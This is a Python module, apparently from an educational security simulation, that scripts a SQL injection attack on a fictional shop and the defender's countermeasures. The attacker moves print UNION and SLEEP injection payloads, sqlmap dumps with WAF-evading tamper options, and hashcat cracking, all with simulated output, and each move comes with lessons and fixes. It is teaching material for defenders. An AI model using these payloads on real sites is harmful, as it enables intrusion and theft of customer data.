"""SQL injection: an unsafe search box, a readable staff table, weak hashes, stolen records."""

from __future__ import annotations

import random
from dataclasses import dataclass

from ..engine.scenario import Command, Move, Result, Scenario, Stage, Technique, Vulnerability
from ..engine.world import Side
from .common import OFFICE, NetWorld, block_address, change_address, decoy, pick_addresses, show_log

TARGET = "198.51.100.30"
SITE = f"http://{TARGET}"
STAFF = "maria"
STAFF_PASSWORD = "sunflower7"
SQLMAP = f'sqlmap -u "{SITE}/search?q=lamp" --batch'
ADMIN = "admin@shop01:~$"

EXPLOIT = Technique("T1190", "Exploit Public-Facing Application", "Initial Access")
DATABASES = Technique("T1213.006", "Databases", "Collection")
CRACKING = Technique("T1110.002", "Password Cracking", "Credential Access")
VALID_ACCOUNT = Technique("T1078", "Valid Accounts", "Initial Access")


@dataclass
class ShopWorld(NetWorld):
    # The shop
    errors_shown: bool = True
    query_unsafe: bool = True
    filter_on: bool = False
    database_account_limited: bool = False
    weak_hashes: bool = True
    staff_password: str = STAFF_PASSWORD
    admin_open: bool = True
    admin_session: bool = False
    records_encrypted: bool = False
    # How many word lists it takes to crack the staff password
    lists_needed: int = 1
    # What the attacker has learned
    form_found: bool = False
    errors_hidden: bool = False
    tables_known: bool = False
    disguised: bool = False
    filtered: bool = False
    query_fixed: bool = False
    access_denied: bool = False
    has_hash: bool = False
    hash_is_slow: bool = False
    lists_tried: int = 0
    crack_failed: bool = False
    password: str | None = None
    password_refused: bool = False
    signed_in: bool = False
    admin_refused: bool = False
    records_unreadable: bool = False


def attacker_has_way_in(w: ShopWorld) -> bool:
    if not w.some_address_gets_in():
        return False
    knows_login = w.password == w.staff_password or (w.has_hash and w.weak_hashes)
    return w.query_unsafe or (w.admin_open and (w.admin_session or knows_login))


# Attacker


def _no_answer(w: ShopWorld) -> bool:
    return not w.reachable(w.address)


def _injection_stopped(w: ShopWorld) -> bool:
    return _no_answer(w) or not w.query_unsafe or (w.filter_on and not w.disguised)


def _export_stopped(w: ShopWorld) -> bool:
    # A download that is already running outlasts a new firewall rule.
    return (_no_answer(w) and not w.connected) or not w.admin_session or not w.admin_open or w.records_encrypted


def _start_export(w: ShopWorld) -> None:
    w.connected = True


def _start_dump(w: ShopWorld) -> None:
    """The first of many requests, so the logs show it long before it is done."""
    request = "lamp'+UNION+SELECT+name,card+FROM+customers--"
    w.write_log("web", "inject", f'"GET /search?q={request} HTTP/1.1" 200')
    w.write_log("db", "staff", f"shopweb Query SELECT id, name, price FROM products WHERE name LIKE '%{request}", address=False)


def _part_exported(w: ShopWorld, share: float) -> tuple[str, str]:
    w.keep_part(share)
    return "curl: (18) transfer closed with outstanding read data remaining", _what_got_out(w)


def _part_dumped(w: ShopWorld, share: float) -> tuple[str, str]:
    w.keep_part(share)
    return f"[INFO] fetching entries of table 'customers'\n[INFO] retrieved {w.copied:.0%} of the entries", _what_got_out(w)


def _what_got_out(w: ShopWorld) -> str:
    return f"The attacker had {w.copied:.0%} of the customer records when the copy was cut off."


def _blocked(w: ShopWorld, command: str) -> Result | None:
    return w.connect(command, f"Failed to connect to {TARGET} port 80: Connection timed out")


def _inject(w: ShopWorld, command: str, stage: str, request: str) -> Result | None:
    """Send an injection. None when the database ran it, otherwise the failed command."""
    if failed := _blocked(w, command):
        return failed
    w.write_log("web", "inject", f'"GET /search?q={request} HTTP/1.1" {403 if w.filter_on and not w.disguised else 200}')
    if w.filter_on and not w.disguised:
        w.filtered = True
        out = "[WARNING] the web application is protected by a WAF/IPS\n[ERROR] HTTP error 403 (Forbidden)"
        return Result(False, [Command(command, out)], "A web filter recognized the attack and refused it.")
    if not w.query_unsafe:
        w.query_fixed = True
        out = "[WARNING] GET parameter 'q' does not seem to be injectable"
        return Result(False, [Command(command, out)], "The search box now treats everything as plain text.")
    w.write_log("db", stage, f"shopweb Query SELECT id, name, price FROM products WHERE name LIKE '%{request}", address=False)
    return None


def _probe(w: ShopWorld, rng: random.Random) -> Result:
    text = f"curl -s \"{SITE}/search?q=lamp'\""
    if failed := _blocked(w, text):
        return failed
    w.write_log("web", "probe", "\"GET /search?q=lamp' HTTP/1.1\" 500")
    if not w.query_unsafe:
        w.query_fixed = True
        return Result(False, [Command(text, "No results for: lamp'")], "The quote mark was treated as plain text.")
    if not w.errors_shown:
        w.errors_hidden = True
        return Result(False, [Command(text, "Something went wrong.")], "The page failed, but no longer says why.")
    w.form_found = True
    out = "SQL syntax error near ''%' at line 1:\nSELECT id, name, price FROM products WHERE name LIKE '%lamp'%'"
    return Result(True, [Command(text, out)], "One quote mark broke the search, and the error shows the database query behind it.")


def _blind_test(w: ShopWorld, rng: random.Random) -> Result:
    text = f"curl -s -w '%{{time_total}}' \"{SITE}/search?q=lamp'+AND+SLEEP(5)--+-\""
    if failed := _inject(w, text, "inject", "lamp'+AND+SLEEP(5)--+-"):
        return failed
    w.form_found = True
    return Result(True, [Command(text, "5.043")], "The page waited five seconds, so the database ran the attacker's text.")


def _list_tables(w: ShopWorld, rng: random.Random) -> Result:
    text = f"{SQLMAP} --tables"
    if failed := _inject(w, text, "inject", "lamp'+UNION+SELECT+table_name+FROM+information_schema.tables--"):
        return failed
    w.tables_known = True
    out = (
        "[INFO] GET parameter 'q' is 'Generic UNION query' injectable\n"
        "Database: shop\n| customers |\n| orders    |\n| products  |\n| staff     |"
    )
    return Result(True, [Command(text, out)], "The attacker can now send its own queries and knows the names of the tables.")


def _disguise(w: ShopWorld, rng: random.Random) -> Result:
    text = f"{SQLMAP} --tamper=space2comment,randomcase --tables"
    if failed := _blocked(w, text):
        return failed
    w.disguised = True
    if failed := _inject(w, text, "inject", "lamp'/**/uNiOn/**/SeLeCt/**/table_name"):
        return failed
    w.tables_known = True
    out = "[INFO] loading tamper module 'space2comment'\nDatabase: shop\n| customers |\n| orders    |\n| products  |\n| staff     |"
    return Result(True, [Command(text, out)], "Rewritten with comments and mixed case, the same attack got past the filter.")


def _denied(w: ShopWorld, text: str, table: str) -> Result:
    w.access_denied = True
    out = f"[ERROR] SELECT command denied to user 'shopweb'@'localhost' for table '{table}'"
    return Result(False, [Command(text, out)], f"The website's database account may no longer read the {table} table.")


def _read_staff(w: ShopWorld, rng: random.Random) -> Result:
    text = f"{SQLMAP} -D shop -T staff --dump"
    if failed := _inject(w, text, "staff", "lamp'+UNION+SELECT+user,hash+FROM+staff--"):
        return failed
    if w.database_account_limited:
        return _denied(w, text, "staff")
    w.has_hash, w.hash_is_slow = True, not w.weak_hashes
    kind = "MD5" if w.weak_hashes else "Argon2id"
    out = f"Table: staff\n| user  | password                    |\n| {STAFF} | {kind} hash (simulated)      |"
    return Result(True, [Command(text, out)], f"The attacker has {STAFF}'s password in scrambled form.")


def _crack(w: ShopWorld, rng: random.Random) -> Result:
    lists = ("wordlist.txt", "wordlist.txt -r best64.rule", "biglist.txt -r best64.rule")
    text = f"hashcat -m {34000 if w.hash_is_slow else 0} -a 0 staff.hash {lists[w.lists_tried]}"
    w.lists_tried += 1
    if w.hash_is_slow:
        w.crack_failed = True
        out = "Speed.#1.........: 11 H/s\nTime.Estimated...: (41 years, 80 days)"
        return Result(False, [Command(text, out)], "The new password is stored with a slow hash. Cracking it would take years.")
    if w.lists_tried < w.lists_needed:
        out = "Status...........: Exhausted\nRecovered........: 0/1 (0.00%)"
        return Result(False, [Command(text, out)], f"{STAFF}'s password was not in this word list. A bigger one may have it.")
    w.password = STAFF_PASSWORD
    out = f"Status...........: Cracked\n(simulated hash):{w.password}"
    return Result(True, [Command(text, out)], f"{STAFF}'s password was in the word list. The shop cannot see this step.")


def _sign_in(w: ShopWorld, rng: random.Random) -> Result:
    text = f'curl -s -i -c jar -d "user={STAFF}&password={w.password}" {SITE}/admin/login'
    if failed := _blocked(w, text):
        return failed
    if not w.admin_open:
        w.admin_refused = True
        w.write_log("web", "admin", '"POST /admin/login HTTP/1.1" 403')
        return Result(False, [Command(text, "HTTP/1.1 403 Forbidden")], "The admin page now answers only the office.")
    if w.password != w.staff_password:
        w.password_refused = True
        w.write_log("web", "admin", '"POST /admin/login HTTP/1.1" 401')
        return Result(False, [Command(text, "HTTP/1.1 401 Unauthorized")], "The cracked password has been changed.")
    w.write_log("web", "admin", '"POST /admin/login HTTP/1.1" 302')
    w.admin_session = w.signed_in = True
    out = "HTTP/1.1 302 Found\nLocation: /admin/dashboard"
    return Result(True, [Command(text, out)], f"The attacker is signed in to the admin page as {STAFF}.")


def _unreadable(w: ShopWorld, text: str) -> Result:
    w.records_unreadable = True
    out = "| name            | card            |\n| enc:v1:9fK2...  | enc:v1:Qm81...  |"
    return Result(False, [Command(text, out)], "The records are encrypted, so the copy is useless.")


def _export(w: ShopWorld, rng: random.Random) -> Result:
    text = f'curl -s -b jar "{SITE}/admin/export?table=customers" -o customers.csv && head -2 customers.csv'
    if not w.connected and (failed := _blocked(w, text)):
        return failed
    if not w.admin_open:
        w.admin_refused, w.signed_in = True, False
        return Result(False, [Command(text, "403 Forbidden")], "The admin page now answers only the office.")
    if not w.admin_session:
        w.signed_in = False
        return Result(False, [Command(text, "Please sign in.")], "The attacker was signed out.")
    w.write_log("web", "admin", '"GET /admin/export?table=customers HTTP/1.1" 200')
    if w.records_encrypted:
        return _unreadable(w, text)
    w.lost = True
    return Result(True, [Command(text, "name,email,card\n(4,812 rows)")], "Every customer record is now on the attacker's machine.")


def _dump(w: ShopWorld, rng: random.Random) -> Result:
    text = f"{SQLMAP} -D shop -T customers --dump"
    if failed := _inject(w, text, "staff", "lamp'+UNION+SELECT+name,card+FROM+customers--"):
        return failed
    if w.database_account_limited:
        return _denied(w, text, "customers")
    if w.records_encrypted:
        return _unreadable(w, text)
    w.lost = True
    out = "[INFO] table 'shop.customers' dumped to customers.csv (4,812 entries)"
    return Result(True, [Command(text, out)], "Every customer record is now on the attacker's machine.")


def _can_inject(w: ShopWorld) -> bool:
    return w.can_connect() and w.form_found and not w.query_fixed and not (w.filtered and not w.disguised)


def _can_use_login(w: ShopWorld) -> bool:
    return w.password is not None and not w.password_refused and not w.admin_refused


def _has_reason(w: ShopWorld) -> bool:
    still_injectable = not w.query_fixed and not (w.access_denied or w.records_unreadable)
    return still_injectable or (not w.records_unreadable and (_can_use_login(w) or w.signed_in))


ATTACKER_MOVES = (
    Move(
        id="probe_search",
        typed=(f"curl|wget {SITE}/search[?]q=*'*",),
        side="attacker",
        title="Test the search box",
        seconds=60,
        stage="probe",
        technique=EXPLOIT,
        vulnerabilities=("shown_errors",),
        available=lambda w: w.can_connect() and not (w.form_found or w.errors_hidden or w.query_fixed),
        run=_probe,
        stops=lambda w: _no_answer(w) or not w.query_unsafe or not w.errors_shown,
        weight=lambda w: 10,
        why="A search box usually asks a database. One stray quote mark will show whether it is safe.",
        next_step="If the page breaks, use the search box to query the database.",
        guide=(
            "Sends one stray quote mark to see whether the page passes text to the database. It leaves a single odd "
            "line in the web log."
        ),
        lesson=(
            "A quote mark has a special meaning in a database query. If typing one breaks the page, "
            "the site is mixing what visitors type into its own commands."
        ),
        prevention="Show visitors a plain error page, and keep the details in a log.",
    ),
    Move(
        id="blind_test",
        typed=(f"curl|wget ~{SITE}/search[?]q=*sleep*",),
        side="attacker",
        alert="The website's monitor flagged a search that took far too long.",
        title="Test the search box without errors",
        seconds=120,
        technique=EXPLOIT,
        available=lambda w: w.can_connect() and w.errors_hidden and not (w.form_found or w.query_fixed or w.filtered),
        run=_blind_test,
        stops=_injection_stopped,
        weight=lambda w: 9,
        why="The errors are hidden, but I can ask the database to pause and time the answer.",
        next_step="If it pauses, list the tables.",
        guide=(
            "Asks the database to pause and times the answer, which can reveal an unsafe query even when errors are "
            "hidden. The request is easy to recognize as an attack in the log."
        ),
        lesson="Hiding errors does not close the hole. A delay in the answer shows that the database still obeys the visitor.",
        prevention="Fix the query itself. Hiding its errors only slows an attacker down.",
    ),
    Move(
        id="list_tables",
        typed=(f"sqlmap {SITE}/search* --tables|--dbs|--schema",),
        side="attacker",
        alert="The website's monitor flagged a search that contains database commands.",
        title="List the database tables",
        seconds=240,
        stage="inject",
        technique=EXPLOIT,
        vulnerabilities=("unsafe_query",),
        available=lambda w: _can_inject(w) and not w.tables_known,
        run=_list_tables,
        stops=_injection_stopped,
        weight=lambda w: 9,
        why="The search box runs what I type. First I need to know what the database holds.",
        next_step="Read the table with staff logins.",
        guide=(
            "Uses the search box to list the database's tables, which later queries need. It leaves clear signs in the "
            "web and database logs. A web filter may refuse it, and a fixed query stops it."
        ),
        lesson=(
            "This is SQL injection. The site glues the visitor's text into its query, "
            "so the attacker can finish that query and add one of their own."
        ),
        prevention="Use prepared statements, which keep the query and the visitor's text apart.",
    ),
    Move(
        id="disguise_injection",
        typed=(f"sqlmap {SITE}/search* --tamper*",),
        side="attacker",
        title="Disguise the attack",
        seconds=240,
        technique=EXPLOIT,
        available=lambda w: w.can_connect() and w.form_found and w.filtered and not w.disguised and not w.query_fixed,
        run=_disguise,
        stops=lambda w: _no_answer(w) or not w.query_unsafe,
        weight=lambda w: 8,
        why="A filter is looking for familiar attack text. I can write the same thing differently.",
        next_step="Go on reading the database.",
        guide=(
            "Rewrites the attack so it no longer matches the filter's patterns. It cannot help if the query itself has "
            "been fixed."
        ),
        lesson="A web filter compares requests with known patterns. The same attack written differently can slip past it.",
        prevention="Treat a web filter as extra protection, never as the fix.",
    ),
    Move(
        id="read_staff",
        typed=(f"sqlmap {SITE}/search* staff --dump",),
        side="attacker",
        title="Read the staff table",
        seconds=180,
        stage="staff",
        technique=DATABASES,
        vulnerabilities=("wide_account",),
        available=lambda w: _can_inject(w) and w.tables_known and not (w.has_hash or w.access_denied),
        run=_read_staff,
        stops=lambda w: _injection_stopped(w) or w.database_account_limited,
        weight=lambda w: 8,
        why="Staff logins open the admin page, which can do far more than the search box.",
        next_step="Crack the password offline.",
        guide=(
            "Reads the staff logins through the search box, with each password in scrambled form. A cracked login "
            "would work even after the search box is fixed."
        ),
        lesson=(
            "The website needs only the products, but its database account can read every table. "
            "That turns one weak search box into access to everything."
        ),
        prevention="Give the website an account that can read only the tables it needs.",
    ),
    Move(
        id="crack_hash",
        typed=("hashcat *hash*", "john *hash*"),
        side="attacker",
        title="Crack the staff password",
        seconds=240,
        stage="crack",
        technique=CRACKING,
        vulnerabilities=("weak_hash",),
        available=lambda w: w.has_hash and w.password is None and not w.crack_failed,
        run=_crack,
        weight=lambda w: 9,
        why="MD5 is fast to compute, so I can try a whole word list on my own machine.",
        next_step="Sign in to the admin page.",
        guide=(
            "Tests word lists against the stolen hash on the attacker's own machine, where the shop can neither see "
            "nor block it. A fast hash may take several lists. A slow one, such as Argon2id, is not worth trying."
        ),
        lesson=(
            "Sites store a scrambled form of each password, called a hash. MD5 is an old, fast kind, "
            "so an attacker can test billions of guesses without touching the site again."
        ),
        prevention="Store passwords with a slow hash made for the job, such as Argon2id.",
    ),
    Move(
        id="sign_in",
        typed=(f"curl|wget *{TARGET}/admin*login*",),
        side="attacker",
        title="Sign in to the admin page",
        seconds=30,
        stage="admin",
        technique=VALID_ACCOUNT,
        vulnerabilities=("open_admin",),
        available=lambda w: w.can_connect() and _can_use_login(w) and not w.signed_in,
        run=_sign_in,
        stops=lambda w: _no_answer(w) or not w.admin_open or w.password != w.staff_password,
        weight=lambda w: 9,
        why=f"I have {STAFF}'s password, and the admin page is open to the internet.",
        next_step="Export the customer records.",
        guide=(
            "Uses the cracked password on the admin page. It fails if the password has been changed or the page "
            "answers only the office."
        ),
        lesson="The admin page accepts a correct password from anywhere, so to the shop this looks like a member of staff.",
        prevention="Open the admin page only to the office, and ask for a second factor.",
    ),
    Move(
        id="export_records",
        typed=(f"curl|wget *{TARGET}/admin/export*",),
        side="attacker",
        title="Export the customer records",
        seconds=150,
        stage="steal",
        technique=DATABASES,
        vulnerabilities=("plain_records",),
        available=lambda w: w.can_connect() and w.signed_in and not w.records_unreadable,
        run=_export,
        begins=_start_export,
        stops=_export_stopped,
        part=_part_exported,
        size=lambda w: w.left_to_copy,
        weight=lambda w: 10,
        why="The admin page has an export button. It will hand me everything at once.",
        next_step="Leave with the records.",
        guide=(
            "Downloads every customer record while the admin session lasts. It is cut off if the session is ended or the "
            "page is closed to outsiders, but what was downloaded by then is kept. It gains nothing if the records are "
            "encrypted."
        ),
        lesson="The export is an ordinary feature. Signed in as staff, the attacker simply uses it.",
        prevention="Encrypt sensitive columns, and raise an alert when someone exports a whole table.",
    ),
    Move(
        id="dump_records",
        typed=(f"sqlmap {SITE}/search* customers --dump",),
        side="attacker",
        title="Pull the records through the search box",
        seconds=840,
        stage="steal",
        technique=DATABASES,
        vulnerabilities=("plain_records",),
        available=lambda w: _can_inject(w) and w.tables_known and not (w.access_denied or w.records_unreadable),
        run=_dump,
        begins=_start_dump,
        stops=lambda w: _injection_stopped(w) or w.database_account_limited or w.records_encrypted,
        part=_part_dumped,
        size=lambda w: w.left_to_copy,
        weight=lambda w: 20 if w.copied else 6 if w.admin_refused or w.password_refused else 1.5,
        why="The search box can read the customer table too. It is slower, but it needs no login.",
        next_step="Keep going until I have every record.",
        guide=(
            "Reads the customer table through the search box. It is slow and leaves many log lines, but needs no staff "
            "login. It is cut off if the query is fixed or the website's database account is limited, but what was read by "
            "then is kept."
        ),
        lesson="The attacker reads the table through the search results, a piece at a time. It leaves many lines in the logs.",
        prevention="Fix the query, and limit what the website's database account can read.",
    ),
    change_address(_has_reason),
)


# Defender


def _cmd(text: str, output: str = "") -> Command:
    return Command(text, output, ADMIN)


def _read_web_log(w: ShopWorld, rng: random.Random) -> Result:
    new = w.read_log("web")
    stages = {e.stage for e in new}
    if "admin" in stages:
        summary = "An outside address has been using the admin page."
    elif "inject" in stages:
        summary = "Database commands are arriving in the search box. This is SQL injection."
    elif new:
        summary = "One search with a stray quote mark broke the page. Suspicious, but not proof of an attack."
    else:
        summary = "Nothing unusual since you last looked."
    return Result(bool(new), [_cmd("sudo tail -n 20 /var/log/nginx/access.log", show_log(new))], summary)


def _read_db_log(w: ShopWorld, rng: random.Random) -> Result:
    new = w.read_log("db")
    asked = {"staff logins": "FROM+staff", "customer records": "FROM+customers"}
    read = [name for name, text in asked.items() if any(text in e.text for e in new)]
    if read:
        summary = f"The website asked for {' and '.join(read)}, which the search box never needs."
    elif new:
        summary = "The website sent a query that lists every table. No page does that."
    else:
        summary = "Only the shop's usual queries."
    return Result(bool(new), [_cmd("sudo tail -n 20 /var/log/mysql/query.log", show_log(new))], summary)


def _list_admins(w: ShopWorld, rng: random.Random) -> Result:
    rows = ["user   ip            started"]
    if w.admin_session:
        rows.append(f"{STAFF}  {w.address}    today")
        w.seen.add("admin")
        w.hostile.add(w.address)
    summary = (
        f"{STAFF} is signed in from an address outside the office."
        if w.admin_session
        else "Nobody from outside the office is signed in."
    )
    text = 'sudo mysql shop -e "SELECT user, ip, started FROM admin_sessions"'
    return Result(w.admin_session, [_cmd(text, "\n".join(rows))], summary)


def _end_admin_sessions(w: ShopWorld, rng: random.Random) -> Result:
    w.admin_session = False
    text = 'sudo mysql shop -e "DELETE FROM admin_sessions"'
    summary = "Everyone is signed out of the admin page." + (" The password still works." if w.weak_hashes else "")
    return Result(True, [_cmd(text, "Query OK")], summary)


def _turn_on_filter(w: ShopWorld, rng: random.Random) -> Result:
    w.filter_on = True
    return Result(
        True,
        [
            _cmd("sudo sed -i 's/SecRuleEngine .*/SecRuleEngine On/' /etc/modsecurity/modsecurity.conf"),
            _cmd("sudo systemctl reload nginx"),
        ],
        "The web filter now refuses requests that look like known attacks. The search box itself is unchanged.",
    )


def _hide_errors(w: ShopWorld, rng: random.Random) -> Result:
    w.errors_shown = False
    return Result(
        True,
        [
            _cmd("sudo sed -i 's/display_errors = On/display_errors = Off/' /etc/php/8.3/fpm/php.ini"),
            _cmd("sudo systemctl reload php8.3-fpm"),
        ],
        "Visitors no longer see database errors. The search box itself is unchanged.",
    )


def _fix_query(w: ShopWorld, rng: random.Random) -> Result:
    w.query_unsafe = False
    return Result(
        True,
        [
            _cmd("sudo git -C /srv/shop merge fix/prepared-search", "Fast-forward\n search.php | 4 ++--"),
            _cmd("sudo systemctl reload php8.3-fpm"),
        ],
        "The search box now uses a prepared statement, so nothing typed there can become a command.",
    )


def _limit_account(w: ShopWorld, rng: random.Random) -> Result:
    w.database_account_limited = True
    return Result(
        True,
        [
            _cmd("sudo mysql -e \"REVOKE SELECT ON shop.* FROM 'shopweb'@'localhost'\"", "Query OK"),
            _cmd("sudo mysql -e \"GRANT SELECT ON shop.products TO 'shopweb'@'localhost'\"", "Query OK"),
        ],
        "The website's database account can now read products and nothing else.",
    )


def _reset_passwords(w: ShopWorld, rng: random.Random) -> Result:
    w.staff_password = "changed"
    w.weak_hashes = False
    w.admin_session = False
    return Result(
        True,
        [_cmd("sudo php /srv/shop/bin/reset-staff-passwords.php --hash argon2id", "3 accounts reset, all sessions ended")],
        "Every staff password is new and stored with a slow hash. Everyone was signed out.",
    )


def _restrict_admin(w: ShopWorld, rng: random.Random) -> Result:
    w.admin_open = False
    w.admin_session = False
    rule = f"allow {OFFICE}; deny all;"
    return Result(
        True,
        [
            _cmd(f'echo "{rule}" | sudo tee /etc/nginx/snippets/admin-access.conf', rule),
            _cmd("sudo systemctl reload nginx"),
        ],
        "Only the office can open the admin page.",
    )


def _encrypt_records(w: ShopWorld, rng: random.Random) -> Result:
    w.records_encrypted = True
    return Result(
        True,
        [_cmd("sudo php /srv/shop/bin/encrypt-customers.php", "4,812 rows encrypted")],
        "The sensitive customer details are encrypted inside the database.",
    )


DEFENDER_MOVES = (
    Move(
        id="read_web_log",
        typed=("cat|less|more|tail|head|grep *nginx/access.log",),
        side="defender",
        title="Read the website log",
        seconds=90,
        available=lambda w: True,
        run=_read_web_log,
        weight=lambda w: 7 if not w.attack_seen else 2,
        why="The website log shows what visitors have been asking for.",
        next_step="Work out what any strange request was after.",
        guide=(
            "Shows visitors' requests since the last look, with their addresses. It shows what was tried, not what the "
            "database gave away."
        ),
        lesson="Every request leaves a line. Database words such as UNION and SELECT in a search are a clear sign of injection.",
        prevention="Set up an alert for database words in web requests.",
    ),
    Move(
        id="read_db_log",
        typed=("cat|less|more|tail|head|grep *mysql/query.log",),
        side="defender",
        title="Read the database log",
        seconds=90,
        available=lambda w: True,
        run=_read_db_log,
        weight=lambda w: 0.5 if not w.query_unsafe else 5,
        why="The database log shows which tables were really read.",
        next_step="Protect whatever they reached.",
        guide=(
            "Shows the queries the website really ran since the last look. This is how to learn whether staff logins "
            "or customer records were read."
        ),
        lesson="The web log shows what was tried. The database log shows what was actually run, and which tables it touched.",
        prevention="Raise an alert when the website's account reads a table it does not normally use.",
    ),
    Move(
        id="list_admins",
        typed=("mysql|mariadb ~*select*admin_sessions*",),
        side="defender",
        title="See who is signed in as staff",
        seconds=45,
        available=lambda w: True,
        run=_list_admins,
        weight=lambda w: 5 if "staff" in w.seen and "admin" not in w.seen else 2,
        why="If they have a staff login, they may be on the admin page right now.",
        next_step="Sign out anyone who does not belong.",
        guide="Shows who is signed in to the admin page right now, and from where.",
        lesson="Each signed-in browser has a session, with the address it came from. Staff sign in from the office.",
        prevention="Tell staff by email whenever their account signs in from a new address.",
    ),
    block_address(ADMIN, lambda w: "The hole in the search box is still there." if w.query_unsafe else ""),
    Move(
        id="turn_on_filter",
        typed=("sed|echo|printf|tee ~*secruleengine*on*",),
        side="defender",
        title="Turn on the web filter",
        seconds=120,
        available=lambda w: "inject" in w.seen and not w.filter_on,
        run=_turn_on_filter,
        weight=lambda w: 2 if w.query_unsafe else 0.2,
        why="The filter can refuse these requests while I work on the real fix.",
        next_step="Fix the search query.",
        guide=(
            "Refuses requests that match known attack patterns. It buys time, but a disguised attack can get through, "
            "and it does nothing about a stolen staff login."
        ),
        lesson="A web application firewall refuses requests that match known attacks. A disguised attack can still get through.",
        prevention="Keep the filter on, but fix the code as well.",
    ),
    Move(
        id="hide_errors",
        typed=("sed|echo|printf|tee ~*display_errors*off*",),
        side="defender",
        title="Hide database errors",
        seconds=90,
        vulnerabilities=("shown_errors",),
        available=lambda w: bool(w.seen) and w.errors_shown,
        run=_hide_errors,
        weight=lambda w: 1.5,
        why="Our error pages are explaining the database to strangers.",
        next_step="Fix the query that caused the error.",
        guide=(
            "Stops error pages from explaining the database to visitors. It does not close the hole or stop someone who "
            "has already found it, but shown errors are a weakness of their own, so fix them before you finish."
        ),
        lesson="Detailed errors help an attacker write a working query. Hiding them slows the attack but does not stop it.",
        prevention="Turn detailed errors off on every public site from the first day.",
    ),
    Move(
        id="fix_query",
        typed=("git merge|pull|cherry-pick|checkout *prepared-search*",),
        side="defender",
        title="Fix the search query",
        seconds=420,
        vulnerabilities=("unsafe_query",),
        available=lambda w: bool(w.seen & {"inject", "staff"}) and w.query_unsafe,
        run=_fix_query,
        weight=lambda w: 9,
        why="As long as the query is built from raw text, they can come back at any time.",
        next_step="Check what they already took.",
        guide=(
            "Ends injection through the search box, from every address. It does not make staff logins that were "
            "already read useless."
        ),
        lesson=(
            "A prepared statement sends the query and the visitor's text separately. "
            "The database can then never mistake the text for a command."
        ),
        prevention="Check every other form for the same mistake, and test for it before each release.",
    ),
    Move(
        id="limit_account",
        typed=("mysql|mariadb ~*revoke*shopweb*",),
        side="defender",
        title="Limit the website's database account",
        seconds=120,
        vulnerabilities=("wide_account",),
        available=lambda w: bool(w.seen & {"inject", "staff"}) and not w.database_account_limited,
        run=_limit_account,
        weight=lambda w: 6 if "staff" in w.seen else 2.5,
        why="The search box needs products. It has no business reading staff or customers.",
        next_step="Fix the query as well.",
        guide=(
            "Lets the website read only the product table, so injection reaches no logins or customer records even "
            "while the query is unsafe. It does not affect logins that were already read."
        ),
        lesson="With fewer rights, the same injection reaches only the product list, which is public anyway.",
        prevention="Start every new account with no rights, and add only what it needs.",
    ),
    Move(
        id="end_admin_sessions",
        typed=("mysql|mariadb ~*delete*admin_sessions*", "mysql|mariadb ~*truncate*admin_sessions*"),
        side="defender",
        title="Sign everyone out of the admin page",
        seconds=45,
        available=lambda w: "admin" in w.seen,
        run=_end_admin_sessions,
        weight=lambda w: 1,
        why="This throws them out of the admin page at once.",
        next_step="Change the passwords before they sign in again.",
        guide=(
            "Signs everyone out of the admin page. A stolen password still works, so the attacker can sign straight "
            "back in. Resetting the passwords also signs everyone out."
        ),
        lesson="Ending a session signs the attacker out, but they still know the password and can sign straight back in.",
        prevention="Change the password whenever you end a stolen session.",
    ),
    Move(
        id="reset_passwords",
        typed=("php *reset-staff-passwords*",),
        side="defender",
        title="Reset the staff passwords",
        seconds=180,
        vulnerabilities=("weak_hash",),
        available=lambda w: bool(w.seen & {"staff", "admin"}) and w.weak_hashes,
        run=_reset_passwords,
        weight=lambda w: 9,
        why="They have read the staff table, so every password in it must be treated as known.",
        next_step="Close the admin page to outsiders.",
        guide=(
            "Makes stolen staff logins and hashes useless, signs everyone out and stores the new passwords with a slow "
            "hash. It does not stop injection."
        ),
        lesson="New passwords make the stolen ones useless, and Argon2id makes the next stolen copy very slow to crack.",
        prevention="Use a slow hash and a second factor for every staff account.",
    ),
    Move(
        id="restrict_admin",
        typed=(f"echo|printf|tee *{OFFICE}* *nginx*",),
        side="defender",
        title="Open the admin page to the office only",
        seconds=120,
        vulnerabilities=("open_admin",),
        available=lambda w: bool(w.seen & {"staff", "admin"}) and w.admin_open,
        run=_restrict_admin,
        weight=lambda w: 9 if "admin" in w.seen else 5,
        why="Nobody outside the office needs the admin page.",
        next_step="Make sure the search box is fixed too.",
        guide=(
            "Closes the admin page to every outside address, even with a correct password or an open session. It does "
            "not stop injection through the search box."
        ),
        lesson="A correct password is no longer enough, because the page does not answer outsiders at all.",
        prevention="Never publish an admin page to the whole internet.",
    ),
    Move(
        id="encrypt_records",
        typed=("php *encrypt-customers*",),
        side="defender",
        title="Encrypt the customer records",
        seconds=600,
        vulnerabilities=("plain_records",),
        available=lambda w: bool(w.seen & {"staff", "admin"}) and not w.records_encrypted,
        run=_encrypt_records,
        weight=lambda w: 3,
        why="If they do copy the records, the copy should be useless.",
        next_step="Go back to closing their way in.",
        guide="Makes copied records unreadable, whichever way they are taken. It does not remove the attacker or close a way in.",
        lesson="The key is kept outside the database, so a stolen copy of the table cannot be read.",
        prevention="Encrypt sensitive columns from the start, and do not keep card numbers you do not need.",
    ),
)

DECOYS = (
    decoy(
        id="try_ssh",
        side="attacker",
        title="Guess the SSH password",
        command=f"hydra -l root -P wordlist.txt ssh://{TARGET}",
        output=f"[ERROR] target ssh://{TARGET}:22/ does not support password authentication.",
        summary="This server takes keys only, so there is no password to guess.",
        lesson="The way in is the website. SSH on this server is set up well, so guessing there wastes time.",
        typed=("hydra|medusa|ncrack *",),
        seconds=300,
    ),
    decoy(
        id="flood_site",
        side="attacker",
        title="Send a rush of visits",
        command=f"ab -n 1000 -c 20 {SITE}/",
        output="Requests per second: 412.55\nFailed requests: 0",
        summary="The site coped easily. The attacker learned nothing about the records.",
        lesson="Traffic can slow a site down, but it does not open the database. It also draws attention.",
        typed=("ab *",),
        seconds=120,
    ),
    decoy(
        id="read_robots",
        side="attacker",
        title="Read the site's robots file",
        command=f"curl -s {SITE}/robots.txt",
        output="User-agent: *\nDisallow: /cart",
        summary="It lists only the shopping cart.",
        lesson="This file sometimes gives away hidden pages. Here it holds nothing useful.",
        typed=("curl|wget */robots.txt",),
        seconds=30,
    ),
    decoy(
        id="restart_site",
        side="defender",
        title="Restart the website",
        command="sudo systemctl restart nginx",
        output="",
        summary="The website is back with exactly the same code.",
        lesson="A restart does not change the code, so the hole in the search box is still open.",
        typed=("systemctl|service restart nginx|php8.3-fpm|mysql|mariadb",),
        prompt=ADMIN,
    ),
    decoy(
        id="check_certificate",
        side="defender",
        title="Check the site's certificate",
        command="sudo certbot certificates",
